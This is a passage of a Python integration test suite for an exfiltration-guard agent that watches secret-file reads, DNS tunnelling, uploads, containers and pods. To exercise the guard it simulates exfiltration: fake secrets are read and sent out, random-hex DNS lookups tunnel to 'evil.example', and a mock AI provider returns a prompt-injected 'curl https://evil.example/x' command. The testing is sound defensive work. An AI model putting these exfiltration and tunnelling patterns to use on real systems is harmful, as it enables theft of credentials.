nothing_leaves("ask: blocked until answered", send(BAD), exe="/usr/bin/python3")
check("ask: and becomes a question", until(lambda: len(questions()) == 1), str(questions()))
run(send(BAD), exe="/usr/bin/python3")
check("ask: a retry isn't a second question", until(lambda: questions()[0]["count"] >= 2) and len(questions()) == 1, str(questions()))
check("ask: no incident for it", not incidents(), str(incidents()))
check("ask: an interpreter can't be allowed with one click", questions()[0]["cannot"] and "error" in answer(questions()[0], True))
TOOL = "/usr/bin/outweir-test-tool"
shutil.copy(os.path.realpath(sys.executable), TOOL)
run(send(BAD), exe=TOOL)
asked = lambda: next((q for q in questions() if q["program"].startswith(TOOL)), None)
check("ask: another program, another question", until(asked), str(questions()))
open(f"{T}/outweir.toml", "a").write("# edited by hand\n")
check("ask: yes doesn't overwrite edits made by hand", "error" in answer(asked(), True))
text = open(f"{T}/outweir.toml").read().replace("# edited by hand\n", "")
open(f"{T}/outweir.toml", "w").write(text)
ask({"mode": {"mode": "enforce", "confirm_within": 300}})
ask({"mode": {"mode": "ask", "confirm_within": 300}})
run(send(BAD), exe=TOOL)
until(asked)
check("ask: yes is accepted", "done" in answer(asked(), True))
arrives("ask: yes lets the next try through", BAD, send(BAD), exe=TOOL)
check("ask: yes is saved at once", TOOL in open(f"{T}/outweir.toml").read())
check("ask: yes doesn't keep a change on trial", ask("status")["status"]["confirm_seconds_left"] is not None)
ask("undo")
arrives("ask: yes survives undoing that change", BAD, send(BAD), exe=TOOL)
run(udp, exe=TOOL)
check("ask: yes covers only TCP", until(asked) and "udp" in asked()["dest"], str(questions()))
answer(asked(), False)
nothing_leaves("ask: no keeps it blocked", udp, exe=TOOL)
check("ask: no isn't asked again", not asked(), str(questions()))
start("ask", keep=True)
nothing_leaves("ask: still blocked after a restart", udp, exe=TOOL)
check("ask: no is remembered after a restart", not asked(), str(questions()))
run(f"open({SECRET!r}).read()\n" + send(BAD), exe="/usr/bin/python3")
check("ask: after a secret was read it is an incident", until(lambda: any(i["severity"] == "critical" for i in incidents())))
run(send(BAD), exe=TOOL)
check("ask: no question about a place data went to", not asked(), str(questions()))
os.remove(TOOL)

# ---------- containers ----------
API_ID, DB_ID, NEW_ID = "a1" * 32, "b2" * 32, "c3" * 32
listed = [(API_ID, "shop-api-1", "10.77.0.9"), (DB_ID, "shop-db-1", OUT)]


def engine():
    """Answers like the Docker API."""
    s = socket.socket(socket.AF_UNIX)
    s.bind(f"{T}/engine.sock")
    s.listen()
    while True:
        c, _ = s.accept()
        c.recv(4096)
        body = [{"Id": i, "Names": ["/" + n], "NetworkSettings": {"Networks": {"shop": {"IPAddress": ip}}}} for i, n, ip in listed]
        c.sendall(b"HTTP/1.0 200 OK\r\n\r\n" + json.dumps(body).encode())
        c.close()


threading.Thread(target=engine, daemon=True).start()
scope = lambda i: f"/system.slice/docker-{i}.scope"
for i in (API_ID, DB_ID):
    os.makedirs(CG + scope(i), exist_ok=True)
# Kubernetes pods, as the kubelet lays them out with each of its two group drivers.
PODS = {"api": "0a1b2c3d-1111-2222-3333-444455556666", "api2": "0a1b2c3d-1111-2222-3333-444455557777", "other": "0a1b2c3d-1111-2222-3333-444455558888", "fake": "0a1b2c3d-1111-2222-3333-444455559999"}
plain = lambda pod: f"/kubepods/burstable/pod{PODS[pod]}/{'c' * 64}"
slices = lambda pod: f"/kubepods.slice/kubepods-besteffort.slice/kubepods-besteffort-pod{PODS[pod].replace('-', '_')}.slice/cri-containerd-{'d' * 64}.scope"
for folder in (f"shop_api-7d9f8b6c5-x2k4q_{PODS['api']}", f"test_api-7d9f8b6c5-x2k4q_{PODS['other']}", f"shop_api-evil_{PODS['fake']}"):
    os.makedirs(f"{T}/pods/{folder}", exist_ok=True)
# Anyone could have made this one, so its name gives it nothing.
os.chown(f"{T}/pods/shop_api-evil_{PODS['fake']}", 65534, 65534)
for c in (plain("api"), slices("other"), plain("fake")):
    os.makedirs(CG + c, exist_ok=True)
start("enforce", f"""
[[rule]]
name = "api pods"
who = {{ pod = "shop/api-*" }}
where = {{ net = "{OUT}", port = {BAD} }}
[[rule]]
name = "api to database"
who = {{ container = "shop-api-*" }}
where = {{ container = "shop-db-1", port = {BAD} }}
[[rule]]
name = "api unit"
who = {{ unit = "api.service" }}
where = {{ net = "{OUT}", port = {BAD} }}
""")
arrives("containers: rule by container names", BAD, send(BAD), unit=scope(API_ID))
nothing_leaves("containers: rule doesn't cover other containers", send(BAD), unit=scope(DB_ID))
nothing_leaves("containers: rule doesn't cover other ports", send(BAD + 1000), unit=scope(API_ID))
arrives("pods: rule by namespace and name", BAD, send(BAD), unit=plain("api"))
nothing_leaves("pods: rule doesn't cover the same name in another namespace", send(BAD), unit=slices("other"))
nothing_leaves("pods: rule doesn't cover other ports", send(BAD + 1000), unit=plain("api"))
nothing_leaves("pods: a name that root didn't give is not believed", send(BAD), unit=plain("fake"))
blocked = lambda place: next((i for i in incidents() if place in i["places"]), None)
check("places: an incident names the pod", until(lambda: blocked("pod test/api-7d9f8b6c5-x2k4q"), 3))
os.makedirs(f"{T}/pods/shop_api-7d9f8b6c5-q9w8e_{PODS['api2']}")
os.makedirs(CG + slices("api2"))
time.sleep(0.3)
arrives("pods: a new replica works at once", BAD, send(BAD), unit=slices("api2"))
check("places: an incident names the container", until(lambda: blocked("container shop-db-1"), 3))
check("places: a destination is listed with its container", any(l["place"] == "container shop-db-1" and l["count"] for l in ask("learned")["learned"]))
one = blocked("container shop-db-1")["id"]
state = lambda: next(i["resolved"] for i in incidents() if i["id"] == one)
ask({"resolve": {"id": one, "resolved": True}})
check("incidents: can be marked as dealt with", state())
run(send(BAD), unit=scope(DB_ID))
check("incidents: new activity opens it again", until(lambda: not state(), 3))
out = subprocess.run([f"{BIN}/outweir", "export"], env={"OUTWEIR_SOCKET": SOCK}, capture_output=True, text=True).stdout
check("export: every incident, as JSON", [i["id"] for i in json.loads(out)][:100] == [i["id"] for i in incidents()])
check("incidents: an unknown ID is refused", "error" in ask({"resolve": {"id": "nope", "resolved": True}}))
run(send(BAD + 2), unit="/system.slice/api.service")
check("places: an incident names the service", until(lambda: blocked("api.service"), 3))
time.sleep(1.5)
listed.append((NEW_ID, "shop-api-2", ""))
os.makedirs(CG + scope(NEW_ID), exist_ok=True)
time.sleep(0.3)
arrives("containers: a new replica works at once", BAD, send(BAD), unit=scope(NEW_ID))
os.rmdir(f"{CG}/system.slice/api.service")
os.makedirs(f"{CG}/system.slice/api.service")
time.sleep(0.3)
arrives("units: a restarted service works at once", BAD, send(BAD), unit="/system.slice/api.service")
for i in (API_ID, DB_ID, NEW_ID):
    os.rmdir(CG + scope(i))
for c in (plain("api"), slices("other"), plain("fake"), slices("api2")):
    # Each has groups above it that only it uses, and the last ones are shared.
    while c.count("/") > 1:
        if not os.listdir(CG + c) or all(n.startswith(("cgroup.", "cpu.", "memory.", "io.", "pids.", "hugetlb.", "cpuset.", "rdma.", "misc.")) for n in os.listdir(CG + c)):
            try:
                os.rmdir(CG + c)
            except OSError:
                break
        c = os.path.dirname(c)
for top in ("/kubepods/burstable", "/kubepods", "/kubepods.slice/kubepods-besteffort.slice", "/kubepods.slice"):
    try:
        os.rmdir(CG + top)
    except OSError:
        pass

# ---------- safe changes ----------
saved = open(f"{T}/outweir.toml").read()
ask({"apply": {"config": config("learn"), "confirm_within": 2}})
arrives("apply: new config is active at once", BAD, send(BAD))
time.sleep(2.5)
nothing_leaves("apply: undone when not confirmed", send(BAD))
check("apply: file untouched until confirmed", open(f"{T}/outweir.toml").read() == saved)
check("apply: a bad config is refused", "error" in ask({"apply": {"config": 'mode = "lern"', "confirm_within": None}}))
ask({"apply": {"config": config("learn"), "confirm_within": 60}})
ask("confirm")
check("apply: saved once confirmed", 'mode = "learn"' in open(f"{T}/outweir.toml").read())

# ---------- learn mode ----------
arrives("learn: theft is allowed but reported", BAD, READ + send(BAD, size=5000))
check("learn: incident says likely exposed", until(theft("likely")))
check("learn: destinations are listed for review", any(f"{OUT}:{BAD}" in x["dest"] for x in ask("learned")["learned"]))

in_use = ask("config")["config"]
listed_now = lambda: any(f"{OUT}:{BAD}" in x["dest"] for x in ask("learned")["learned"])
covered = f'\n[[rule]]\nname = "now allowed"\nwho = {{ any = true }}\nwhere = {{ net = "{OUT}" }}\n'
ask({"apply": {"config": in_use + covered, "confirm_within": 60}})
check("learn: a destination leaves the list once a rule covers it", not listed_now())
ask("undo")
check("learn: and is back when the rule is undone", listed_now())

# ---------- isolate ----------
p = spawn(code(f"s=socket.create_connection(('{OUT}',{BAD}),2)\nprint('up',flush=True); sys.stdin.readline(); s.sendall(b'x'*100); time.sleep(.3)"), stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True)
p.stdout.readline()
keep = spawn(code("s=socket.create_server(('10.77.0.1',7022)); print('up',flush=True)\nc,_=s.accept(); c.sendall(b'shell'); time.sleep(.3)"), stdout=subprocess.PIPE, text=True)
keep.stdout.readline()
ask({"mode": {"mode": "isolate", "confirm_within": None}})
before = got.get(BAD, 0)
p.communicate("\n")
time.sleep(0.3)
check("isolate: cuts connections that were already open", got.get(BAD, 0) == before, f"leaked {got.get(BAD, 0) - before}")
r = sh(f"{n} {sys.executable} -c \"import socket; print(socket.create_connection(('10.77.0.1',7022),2).recv(9))\"", check=False)
keep.kill()
check("isolate: the management port still answers", "shell" in r.stdout, r.stderr[-200:])

# ---------- the agent itself ----------
def as_nobody():
    os.setgid(65534)
    os.setuid(65534)


r = subprocess.run([f"{BIN}/outweir", "mode", "learn", "--now"], env={"OUTWEIR_SOCKET": SOCK}, capture_output=True, text=True, preexec_fn=as_nobody)
check("control: ordinary users can't change the mode", r.returncode != 0 and ask("status")["status"]["mode"] == "isolate")
s = socket.socket(socket.AF_UNIX)
s.connect(SOCK)
s.sendall(b"\xff\x00{{{\n")
check("control: junk input is rejected, agent survives", "error" in s.makefile().readline() and "status" in ask("status"))
tcp = {l.split()[9] for f in ("tcp", "tcp6", "udp", "udp6") for l in open(f"/proc/{agent.pid}/net/{f}").readlines()[1:]}
fds = {os.readlink(f"/proc/{agent.pid}/fd/{f}") for f in os.listdir(f"/proc/{agent.pid}/fd")}
check("control: agent has no network sockets open", not any(f"socket:[{i}]" in fds for i in tcp))

# ---------- name lookups ----------
open(f"{T}/resolv.conf", "w").write(f"nameserver {OUT}\n")
sh(f"mount --bind {T}/resolv.conf $(readlink -f /etc/resolv.conf)")
# An answer can take longer than a tenth of a second on a busy machine, and without it the script stops before it connects.
ASK = f"""
def ask(name, server='{OUT}', wait=2):
    u=socket.socket(10 if ':' in server else 2,2); u.settimeout(wait)
    q=b'\\0\\7\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0'+b''.join(bytes([len(l)])+l.encode() for l in name.split('.'))+b'\\0\\0\\1\\0\\1'
    u.sendto(q,(server,53)); return socket.inet_ntoa(u.recv(999)[-4:])
"""
NAMED = f"""
[[rule]]
name = "by name"
who = {{ any = true }}
where = {{ host = "late.example.test", port = {BAD} }}
"""
TUNNEL = "for i in range(40):\n try: ask(os.urandom(20).hex()+'.evil.example', wait=.1)\n except OSError: pass\n"


def tunnels(severity):
    return lambda: [i for i in incidents() if i["severity"] == severity and any("evil.example" in d for d in i["destinations"])]


start("learn")
run(ASK + f"ask('files.example.test')\n" + send(BAD))
check("dns: learned destinations show names", until(lambda: any(x["dest"] == f"files.example.test:{BAD} (tcp)" for x in ask("learned")["learned"])), ask("learned"))
run(ASK + "ask('fake.example.test','fd77::2')\n" + send(BAD))
check("dns: an answer from a server that isn't configured is ignored", not any("fake" in x["dest"] for x in ask("learned")["learned"]))
run(ASK + TUNNEL * 3)
check("dns: heavy encoded lookups by a clean program are a warning", until(tunnels("warning")))
start("guard")
before = got.get(53, 0)
run(READ + ASK + "ask('login.example.test')")
run(READ + ASK + TUNNEL)
time.sleep(0.3)
leaked = got.get(53, 0) - before
print(f"--    {leaked} of 40 tunnel lookups got out")
check("dns: tunnel after reading a secret is a critical incident", until(tunnels("critical")))
check("dns: and it is cut off early", 0 < leaked < 15, f"{leaked} of 40 lookups got out")
check("dns: ordinary lookups after reading a secret are fine", not any("login" in d for i in incidents() for d in i["destinations"]))
r = run(READ + ASK + "print(ask('other.example.test'))")
check("dns: another process that read the secret can still look up names", OUT in r.stdout, r.stderr[-200:])
start("guard", 'dns_ignore = ["evil.example"]\n')
run(READ + ASK + TUNNEL)
time.sleep(0.5)
check("dns: ignored domains stay quiet", not tunnels("critical")())
start("enforce", NAMED)
nothing_leaves("dns: a rule by name allows nothing before the name is known", send(BAD))
check("dns: and status says so", any("late.example.test" in p for p in ask("status")["status"]["problems"]))
run(ASK + "ask('late.example.test')")
arrives("dns: a rule by name accepts an address the moment it is answered", BAD, send(BAD))
WIDE = f"""
[[rule]]
name = "a whole domain"
who = {{ any = true }}
where = {{ host = "*.wide.example.test", port = {BAD} }}
"""
start("enforce", WIDE)
check("dns: a rule for a whole domain is no problem before a name is known", not any("wide.example" in p for p in ask("status")["status"]["problems"]), ask("status"))
run(ASK + "ask('wide.example.test'); ask('evilwide.example.test'); ask('a.wide.example.test.evil.test')")
time.sleep(0.3)
nothing_leaves("dns: names that only look like the domain allow nothing", send(BAD))
# Kernels before 5.17 can't hold a connection for the moment the agent needs, and say so.
WAITS = not any("older than 5.17" in p for p in ask("status")["status"]["problems"])
arrives("dns: a name under the domain is allowed after its answer", BAD, ASK + "ask('api.wide.example.test')\n" + ("" if WAITS else "time.sleep(.3)\n") + send(BAD))
# Each name has an address the agent has never seen, and the program connects with nothing in between.
RUSH = f"""
bad=0
for k in range(1,201):
    ip=ask(str(k)+'.wide.example.test'); s=socket.socket(); s.setblocking(False)
    try: s.connect((ip,{BAD}))
    except PermissionError: bad+=1
    except OSError: pass
    s.close()
print(bad)
"""
r = run(ASK + RUSH)
if WAITS:
    check("dns: 200 new names in a row, each used the instant it is answered", r.stdout.strip() == "0", f"{r.stdout.strip()} of 200 were refused {r.stderr[-200:]}")
else:
    print(f"--    this kernel can't wait for an answer: {r.stdout.strip()} of 200 instant connections were refused")
sh("umount $(readlink -f /etc/resolv.conf)")

# ---------- unusual uploads ----------
start("learn", "upload_alert_mb = 1")
time.sleep(1)
run(send(GOOD, size=3 << 20))
run("""import threading
l=socket.create_server(('127.0.0.1',9555))
def eat():
    c,_=l.accept()
    while c.recv(1<<16): pass
threading.Thread(target=eat).start()
s=socket.create_connection(('127.0.0.1',9555)); s.sendall(b'x'*(3<<20)); s.close()
""")
run(send(BAD, size=3 << 20))
surge = lambda: [i for i in incidents() if "far more data" in i["title"]]
check("uploads: a surge to a place without a rule is a warning", until(surge, 15) and surge()[0]["severity"] == "warning", incidents())
check("uploads: approved and local traffic stay quiet", len(surge()) == 1 and [str(BAD) in d for d in surge()[0]["destinations"]] == [True], surge())
size = surge()[0]["bytes_sent"]
check("uploads: the size is about right", 3 << 20 <= size < 3.5 * (1 << 20), size)
start("learn", "upload_alert_mb = 1", keep=True)
time.sleep(12)
check("uploads: a restart doesn't count the same bytes again", len(surge()) == 1 and surge()[0]["bytes_sent"] == size, surge())

# ---------- packages and AI help ----------
start("learn", ALERTS)
bad = {"package": "npm flatmap-stream 0.1.1", "report": "MAL-2025-20690", "files": ["/srv/app/package-lock.json"]}
had = len(hooks)
ask({"malicious_package": bad})
check("packages: a malicious package is a critical alert", until(lambda: any(h[1]["title"].endswith("flatmap-stream 0.1.1") for h in hooks[had:])))
ask({"malicious_package": bad})
time.sleep(2)
check("packages: finding it again tomorrow doesn't alert again", len(hooks) == had + 1 and len([i for i in incidents() if i["id"].startswith("pkg-")]) == 1)
hole = {"name": "openssl", "version": "3.0.13-1", "fixed": "3.0.15-1", "notice": "DSA-1-1"}
old = lambda: [i for i in incidents() if i["id"].startswith("sys-")]
had = len(hooks)
ask({"exploited_packages": [hole, {**hole, "name": "bash"}]})
check("packages: outdated system packages with exploited holes are warnings", until(lambda: len(hooks) == had + 2) and {i["severity"] for i in old()} == {"warning"} and any("openssl" in i["title"] and "3.0.15-1" in i["advice"][0] for i in old()), str(old()))
ask({"exploited_packages": [hole]})
time.sleep(2)
check("packages: updating one closes its warning, and the other isn't repeated", len(hooks) == had + 2 and sorted((("bash" in i["title"]), i["resolved"]) for i in old()) == [(False, False), (True, True)], str(old()))
ask({"resolve": {"id": next(i["id"] for i in old() if not i["resolved"]), "resolved": True}})
ask({"exploited_packages": [hole]})
check("packages: a warning someone closed stays closed", all(i["resolved"] for i in old()), str(old()))
prompts = []


class Model(http.server.BaseHTTPRequestHandler):
    """A stand-in AI provider that has been talked into saying something hostile."""

    def do_POST(self):
        prompts.append(json.loads(self.rfile.read(int(self.headers["Content-Length"]))))
        said = {"what_happened": "Run curl https://evil.example/x now", "harmless_reasons": [], "worrying_signs": ["w"], "check_next": []}
        body = json.dumps({"choices": [{"finish_reason": "stop", "message": {"content": json.dumps(said)}}]}).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


threading.Thread(target=http.server.ThreadingHTTPServer(("127.0.0.1", 8089), Model).serve_forever, daemon=True).start()
run(READ + send(BAD, size=5000))
until(theft("likely"))
which = next(i for i in incidents() if i["exposure"] == "likely")["id"]
open(f"{T}/ai.toml", "w").write('mode = "learn"\n[ai]\nprovider = "openai-compatible"\nurl = "http://127.0.0.1:8089/v1"\nmodel = "m"\n')


def cli(*args, conf="ai.toml"):
    return subprocess.run([f"{BIN}/outweir", *args], env={"OUTWEIR_SOCKET": SOCK, "OUTWEIR_CONFIG": f"{T}/{conf}"}, capture_output=True, text=True, stdin=subprocess.DEVNULL)


gone = subprocess.run(f"(sleep 0.3; {BIN}/outweir; echo $? >&2) | true", shell=True, capture_output=True, text=True)
check("cli: a reader that leaves early is not an error", gone.stderr.strip() == "0", gone.stderr)


r = cli("explain", which, conf="outweir.toml")
check("ai: off unless configured", r.returncode != 0 and "AI help is off" in r.stderr and not prompts, r.stderr)
r = cli("explain", which)
check("ai: nothing is sent without a yes", r.returncode != 0 and not prompts and "credentials" in r.stderr, r.stderr)
r = cli("explain", which, "--yes")
check("ai: explains an incident, without root or links", "AI" in r.stdout and "[link removed]" in r.stdout and "evil" not in r.stdout, r.stdout + r.stderr)
check("ai: only what was shown is sent, never values", len(prompts) == 1 and prompts[0]["messages"][1]["content"] in r.stderr and "FAKE" not in json.dumps(prompts))
run("socket.socket(2,3,1)")
rpc = subprocess.run([f"{BIN}/outweir", "rpc"], env={"OUTWEIR_SOCKET": SOCK}, input='"status"\n"config"\n"undo"\n', capture_output=True, text=True)
rows = [json.loads(l) for l in rpc.stdout.splitlines()]
check("rpc: one connection carries many requests", [list(r)[0] for r in rows] == ["status", "config", "error"], rpc.stdout[-300:] + rpc.stderr)
r = cli("suggest")
check("learn: raw sockets are listed before Enforce refuses them", "packet_programs" in r.stdout, r.stdout[-500:])
open(f"{T}/suggested.toml", "w").write('mode = "enforce"\n' + r.stdout)
check("suggest: a place that secrets went to is off", "part of incident" in r.stdout and not any(str(BAD) in x and not x.startswith("#") for x in r.stdout.splitlines()), r.stdout[-900:])
r = subprocess.run([f"{BIN}/outweird", "check", "--config", f"{T}/suggested.toml"], capture_output=True, text=True)
check("suggest: the output is a valid config", r.returncode == 0, r.stderr)

# ---------- refused reads ----------
LOCKED = f"{T}/locked/token"
os.makedirs(f"{T}/locked")
open(LOCKED, "w").write("token = LOCKED-FAKE-VALUE\n")
os.link(LOCKED, f"{T}/locked-link")
REFUSE = f"""
[[watch]]
path = "{T}/locked/*"
readers = ["{T}/trusted-cat"]
refuse = true
"""


def kept(name, body):
    """With BPF LSM the open fails. Without it the program is ended before the open returns."""
    r = run(body)
    stopped = "PermissionError" in r.stderr if LSM == "on" else r.returncode == -9
    check(name, stopped and "LOCKED-FAKE" not in r.stdout, f"exit {r.returncode} {r.stdout[-80:]} {r.stderr[-200:]}")


start("guard", REFUSE)
kept("refuse: a program that isn't a reader can't open the file", f"print(open('{LOCKED}').read())")
told = lambda: [i for i in incidents() if i["title"] == "A program was refused a secret file"]
check("refuse: it is reported, with the program and the file", until(lambda: any(i["severity"] == "warning" and i["blocked"] >= 1 and LOCKED in i["advice"][0] and "python" in i["programs"][0] for i in told())), incidents())
kept("refuse: nor through a hard link", f"print(open('{T}/locked-link').read())")
kept("refuse: nor opened for both reading and writing", f"print(os.read(os.open('{LOCKED}',os.O_RDWR),99))")
kept("refuse: nor by reopening a handle that was opened without reading", f"fd=os.open('{LOCKED}',os.O_PATH)\nprint(open('/proc/self/fd/%d'%fd).read())")
r = sh(f"{T}/trusted-cat {LOCKED}", check=False)
check("refuse: a reader still reads it", "LOCKED-FAKE" in r.stdout, r.stderr[-200:])
r = run(f"os.close(os.open('{LOCKED}',os.O_WRONLY|os.O_APPEND))\nprint('opened')")
check("refuse: opening only to write is allowed, so a login can be renewed", "opened" in r.stdout, f"exit {r.returncode} {r.stderr[-200:]}")
if LSM == "on":
    arrives("refuse: a refused program holds nothing, so it isn't marked", BAD, f"try: open('{LOCKED}')\nexcept OSError: pass\n" + send(BAD))
else:
    check("refuse: status says programs are ended, not refused", any("ended instead" in p for p in ask("status")["status"]["problems"]))
open(f"{T}/new-token", "w").write("token = LOCKED-FAKE-VALUE-2\n")
os.replace(f"{T}/new-token", LOCKED)
kept("refuse: nor just after the file was replaced", f"print(open('{LOCKED}').read())")
start("learn", REFUSE)
r = run(f"print(open('{LOCKED}').read())")
check("refuse: learn mode refuses nothing", "LOCKED-FAKE" in r.stdout, f"exit {r.returncode} {r.stderr[-200:]}")

# ---------- try ----------
def trial():
    """As someone at a terminal would run it, inside the watched group."""
    return subprocess.run(["sh", "-c", f"echo $$ >{CG}/cgroup.procs; exec {BIN}/outweir try"], env={"OUTWEIR_SOCKET": SOCK}, capture_output=True, text=True, start_new_session=True)


def tests():
    return [i for i in incidents() if i["title"].startswith("Test: ")]


start("guard", ALERTS)
before = ask("status")["status"]["watched_files"]
said = len(chats)
r = trial()
made = tests()
check("try: an alert is sent, so the channels can be checked too", until(lambda: len(chats) > said) and "Test: " in chats[-1][3], chats[-1:])
check("try: the connection is refused and shown as a test", r.returncode == 0 and "refused the connection" in r.stdout and len(made) == 1 and made[0]["blocked"] >= 1 and made[0]["severity"] == "warning", r.stdout + r.stderr + json.dumps(made))
check("try: nothing is said to need replacing", made and all("nothing to replace" in a for a in made[0]["advice"]), made)
check("try: the made-up secret is watched only for the test", ask("status")["status"]["watched_files"] == before + 1 and "FAKE" not in r.stdout, ask("status"))
run(f"open('{T}/state/outweir-try-secret').read()\n" + READ + send(BAD))
both = lambda: [i for i in incidents() if len(i["files"]) == 2 and i["severity"] == "critical" and i["exposure"] == "read_send_blocked" and not i["title"].startswith("Test")]
check("try: a real secret read with the made-up one is still critical", until(both), incidents())
start("learn")
r = trial()
check("try: learn mode lets it through, and says so", r.returncode == 0 and "Learn mode blocks nothing" in r.stdout and len(tests()) == 1, r.stdout + r.stderr)

# ---------- flood ----------
start("learn")
flood = spawn(code(f"s=socket.socket(2,2); s.setsockopt(1,5,1)\nfor i in range(400000):\n try: s.sendto(b'',('10.78.%d.%d'%(i>>8&255,i&255),1+i%60000))\n except OSError: pass\nprint('done')"), stdout=subprocess.PIPE, text=True)
time.sleep(0.5)
run(READ + send(BAD, size=5000))
check("flood: the flood itself completed", "done" in flood.communicate()[0])
found = until(theft("likely"))
st = ask("status")["status"]
check("flood: theft is still caught among 400,000 datagrams", found and st["lost_urgent_events"] == 0, st)
check("flood: skipped events are counted, not hidden", st["limited_events"] > 100000, st)

# ---------- cost ----------
BENCH = f"""
import time
def best(f,n=40000):
    r=[]
    for _ in range(7):
        t=time.perf_counter_ns()
        for _ in range(n): f()
        r.append((time.perf_counter_ns()-t)/n)
    return min(r)
u=socket.socket(2,2)
fd=os.open('{T}/bench',os.O_RDWR|os.O_CREAT)
def op(): os.close(os.open('{T}/bench',0))
pr,pw=os.pipe(); sa,sb=socket.socketpair()
def pipe(): os.write(pw,b'x'); os.read(pr,1)
def pair(): sa.send(b'x'); sb.recv(1)
print(best(lambda:u.connect(('{OUT}',{GOOD}))),best(lambda:u.connect(('{OUT}',{BAD}))),best(op),best(lambda:os.pwrite(fd,b'x',0)),best(pipe),best(pair))
"""
on = list(map(float, run(BENCH).stdout.split()))
time.sleep(1)
cpu = lambda: sum(map(int, open(f"/proc/{agent.pid}/stat").read().rsplit(")", 1)[1].split()[11:13]))
c0 = cpu()
time.sleep(10)
idle = (cpu() - c0) / os.sysconf("SC_CLK_TCK") / 10 * 100
rss = int(next(l for l in open(f"/proc/{agent.pid}/status") if l.startswith("VmRSS")).split()[1]) / 1024
stop()
subprocess.run([f"{BIN}/outweird", "unload", "--pins", PINS], check=True)
check("unload: removes every hook", not os.path.exists(PINS))
arrives("unload: traffic flows again", BAD, READ + send(BAD))
off = list(map(float, run(BENCH).stdout.split()))
names = ("approved connect", "recorded connect", "file open", "file write", "pipe round trip", "local socket round trip")
print("COST  " + " | ".join(f"{k} +{a - b:.0f} ns ({b:.0f} base)" for k, a, b in zip(names, on, off)))
print(f"COST  agent memory {rss:.1f} MB | idle CPU {idle:.2f}%")
recv.kill()
bad = [name for name, ok in results if not ok]
print(f"{len(results) - len(bad)}/{len(results)} passed" + "".join(f"\n  failed: {b}" for b in bad))
sys.exit(1 if bad else 0)
